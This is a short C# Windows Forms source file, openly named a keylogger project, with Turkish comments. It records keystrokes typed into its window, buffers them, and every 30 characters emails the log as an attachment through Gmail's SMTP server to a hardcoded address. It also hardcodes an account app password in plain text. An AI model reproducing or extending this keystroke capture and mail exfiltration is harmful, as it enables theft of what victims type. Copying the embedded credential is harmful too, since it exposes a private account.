using System;
using System.IO;
using System.Net;
using System.Net.Mail;
using System.Text;
using System.Windows.Forms;

namespace KeyloggerMailProject
{
    public partial class Form1 : Form
    {
        private readonly StringBuilder log = new StringBuilder();
        private int karakterSayisi = 0;     // Toplam girilen karakter
        private int limit = 30;             // 30 karaktere ulaşınca gönder

        public Form1()
        {
            InitializeComponent();

            // Form tüm tuşları önce yakalasın
            this.KeyPreview = true;

            // SADECE KeyPress kullanıyoruz — çiftlenmeyi engeller
            this.KeyPress += Form1_KeyPress;

            // ÖNEMLİ: txtBoxLog veya başka kontrollerde KeyDown/KeyPress handler bağlı OLMASIN.
            // Designer'da (Yıldırım simgesi) bu olaylara atanmış fonksiyon varsa temizleyin.
        }

        private void Form1_KeyPress(object sender, KeyPressEventArgs e)
        {
            // Tek bir karakter üretir (Space, Enter dahil)
            char ch = e.KeyChar;

            // İstersen buraya filtre koyabilirsin (örn. sadece yazdırılabilir karakterler)
            // if (!char.IsControl(ch)) { ... } gibi
            // Ancak burada tüm tuşları yazıyoruz:
            if (ch == '\r') // Enter: satır sonuna çevir
            {
                log.Append(Environment.NewLine);
            }
            else
            {
                log.Append(ch);
            }

            txtBoxLog.Text = log.ToString();
            txtBoxLog.SelectionStart = txtBoxLog.TextLength;
            txtBoxLog.ScrollToCaret();

            karakterSayisi++;

            if (karakterSayisi >= limit)
            {
                SendMailWithAttachment(log.ToString());
                log.Clear();
                karakterSayisi = 0;
                txtBoxLog.Clear();
            }

            // Olayı alt kontrollere iletmeyelim (çifte yazmayı engeller)
            e.Handled = true;
        }

        private void btnSendMail_Click(object sender, EventArgs e)
        {
            if (log.Length > 0)
            {
                SendMailWithAttachment(log.ToString());
                log.Clear();
                karakterSayisi = 0;
                txtBoxLog.Clear();
            }
            else
            {
                MessageBox.Show("Gönderilecek log bulunamadı.");
            }
        }

        private void SendMailWithAttachment(string message)
        {
            string tempDir = Path.GetTempPath();
            string fileName = $"keylog_{DateTime.Now:yyyyMMdd_HHmmss}.txt";
            string filePath = Path.Combine(tempDir, fileName);

            try
            {
                File.WriteAllText(filePath, message, Encoding.UTF8);

                string gonderen = "turkoglusinem33@gmail.com";
                string sifre = "ylgakvqachysezld"; // uygulama şifresi
                string alici = "turkoglusinem33@gmail.com";

                using (var mail = new MailMessage(gonderen, alici))
                {
                    mail.Subject = "Keylogger Log - " + DateTime.Now.ToString("dd.MM.yyyy HH:mm:ss");
                    mail.Body = "Log detayları ekte yer almaktadır.";
                    mail.Attachments.Add(new Attachment(filePath));

                    using (var smtp = new SmtpClient("smtp.gmail.com", 587))
                    {
                        smtp.Credentials = new NetworkCredential(gonderen, sifre);
                        smtp.EnableSsl = true;
                        smtp.Send(mail);
                    }
                }

                MessageBox.Show($"{limit} karakter yazıldı, mail dosya eki ile gönderildi ✅");
            }
            catch (Exception ex)
            {
                MessageBox.Show("Mail gönderilirken hata oluştu: " + ex.Message);
            }
            finally
            {
                try { if (File.Exists(filePath)) File.Delete(filePath); } catch { }
            }
        }
    }
}